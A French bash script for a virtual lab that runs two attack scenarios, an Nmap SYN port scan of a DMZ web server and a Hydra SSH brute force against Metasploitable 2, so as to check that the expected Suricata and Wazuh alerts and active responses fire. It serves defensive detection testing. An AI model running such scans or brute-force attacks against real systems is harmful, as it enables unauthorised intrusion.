#!/bin/bash
# =============================================================================
# Scénario S1 — Balayage de ports depuis le WAN simulé (machine Kali)
# Cible : serveur web de la DMZ (192.168.20.10)
# ATTENTION : à exécuter UNIQUEMENT dans le laboratoire virtuel autorisé.
# =============================================================================
echo "[S1] Nmap SYN scan sur 192.168.20.10 (100 premiers ports)"
nmap -sS -Pn --open -T4 -p 1-100 192.168.20.10
echo "[S1] Résultat attendu : alerte Suricata (sid 1000001) puis règle"
echo "     Wazuh 100214 « balayage de ports depuis le WAN simulé »."

# =============================================================================
# Scénario S2 — Force brute SSH (Hydra) contre Metasploitable 2
# =============================================================================
echo "[S2] Hydra : force brute SSH contre 192.168.20.30 (12 tentatives)"
hydra -L users.txt -P passwords.txt -t 4 -w 5 -V 192.168.20.30 ssh
echo "[S2] Résultat attendu : règle 100101 (8 échecs/60 s, niveau 10),"
echo "     réponse active firewall-drop et notification."
